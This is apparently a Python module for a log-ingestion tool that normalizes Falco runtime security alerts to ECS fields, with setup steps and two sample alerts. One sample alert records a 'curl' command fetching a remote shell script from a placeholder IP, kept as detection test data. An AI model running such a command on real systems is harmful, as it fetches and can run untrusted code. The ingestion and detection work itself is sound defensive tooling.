"""Falco runtime security alerts in JSON (`falco:alerts`).

With `json_output: true` Falco writes each alert as one JSON object: the rule that fired,
its priority, the rendered `output` text and the values behind it in `output_fields`.
Format: https://falco.org/docs/concepts/outputs/channels/
"""

from __future__ import annotations

from typing import Any, Dict, Tuple

from . import SourceType, register
from ._common import (FAILURE, SUCCESS, as_dict, ecs, first, integer, ip, protocol_name, safe,
                      text)


@safe
def normalize(event: Dict[str, Any]) -> Dict[str, Any]:
    """Map one alert to the `ecs` object."""
    rule = text(event.get("rule"))
    if rule is None:
        return {}
    # The keys of output_fields are Falco field names with dots in them, such as
    # `user.name`. They are read as whole keys here.
    values = as_dict(event.get("output_fields"))
    result = text(values.get("evt.res"))
    outcome = None
    if result:
        outcome = SUCCESS if result.upper() == "SUCCESS" else FAILURE
    for key, kind in (("k8s.pod.name", "pod"), ("container.name", "container"),
                      ("container.id", "container")):
        name = text(values.get(key))
        if name and name != "host":
            break
    else:
        name, kind = text(event.get("hostname")), "host"
    return ecs({
        "event.action": rule,
        "event.outcome": outcome,
        "event.provider": "falco",
        "user.name": text(values.get("user.name")),
        "user.id": first(values.get("user.uid"), values.get("user.loginuid")),
        "source.ip": ip(values.get("fd.cip")),
        "source.port": integer(values.get("fd.cport")),
        "destination.ip": ip(values.get("fd.sip")),
        "destination.port": integer(values.get("fd.sport")),
        "network.transport": protocol_name(values.get("fd.l4proto")),
        "resource.name": name,
        "resource.type": kind if name else None,
        "error.code": result if outcome == FAILURE else None,
    })


SETUP = """\
1. In `falco.yaml` set `json_output: true`, and `json_include_output_property: true`
   to keep the rendered text beside the field values.
2. Send the alerts somewhere a forwarder can pick them up. Either enable `file_output`
   (one JSON object per line) and ship that file to S3, or run Falcosidekick with its
   AWS S3 or Amazon Data Firehose output. `http_output` can also post straight to a
   Trailgrep push receiver.
3. Allow the role that Trailgrep ingests with to call `s3:ListBucket` and `s3:GetObject`
   on the bucket.
4. In Trailgrep add an S3 source (or a push receiver) of type `falco:alerts`.
5. Falcosidekick renames some keys when it writes to S3. If your objects hold its
   format, check a sample event in Trailgrep before you write detection rules.
"""

# The first sample is the JSON example of the Falco page above, unchanged. The second is
# the same shape for a rule on a network connection, with a failed system call.
SAMPLES: Tuple[Dict[str, Any], ...] = (
    {
        "hostname": "falco-xczjd",
        "output": "13:44:05.478445995: Critical A shell was spawned in a container with an "
                  "attached terminal (user=root user_loginuid=-1 k8s.ns=default "
                  "k8s.pod=kubecon container=ee97d9c4186f shell=sh parent=runc "
                  "cmdline=sh -c clear; (bash || ash || sh) terminal=34816 "
                  "container_id=ee97d9c4186f image=docker.io/library/alpine)",
        "priority": "Critical",
        "rule": "Terminal shell in container",
        "source": "syscall",
        "tags": ["container", "mitre_execution", "shell"],
        "time": "2023-05-25T13:44:05.478445995Z",
        "output_fields": {
            "container.id": "ee97d9c4186f",
            "container.image.repository": "docker.io/library/alpine",
            "evt.time": 1685022245478445995,
            "k8s.ns.name": "default",
            "k8s.pod.name": "kubecon",
            "proc.cmdline": "sh -c clear; (bash || ash || sh)",
            "proc.name": "sh",
            "proc.pname": "runc",
            "proc.tty": 34816,
            "user.loginuid": -1,
            "user.name": "root",
        },
    },
    {
        "hostname": "worker-03",
        "output": "11:40:02.118204551: Notice Unexpected outbound connection destination "
                  "(command=curl -s http://203.0.113.80:8080/x.sh connection=10.0.1.25:51822->"
                  "203.0.113.80:8080 user=www-data container_id=host)",
        "priority": "Notice",
        "rule": "Unexpected outbound connection destination",
        "source": "syscall",
        "tags": ["network", "mitre_command_and_control"],
        "time": "2026-12-20T11:40:02.118204551Z",
        "output_fields": {
            "container.id": "host",
            "evt.res": "ECONNREFUSED",
            "evt.time": 1797766802118204551,
            "fd.cip": "10.0.1.25",
            "fd.cport": 51822,
            "fd.l4proto": "tcp",
            "fd.sip": "203.0.113.80",
            "fd.sport": 8080,
            "proc.cmdline": "curl -s http://203.0.113.80:8080/x.sh",
            "user.name": "www-data",
            "user.uid": 33,
        },
    },
)

SOURCE = register(SourceType(
    id="falco:alerts",
    title="Falco alerts",
    category="endpoint",
    connection=("s3", "push"),
    default_format="jsonl",
    timestamp_paths=("time",),
    normalize=normalize,
    setup=SETUP,
    samples=SAMPLES,
))
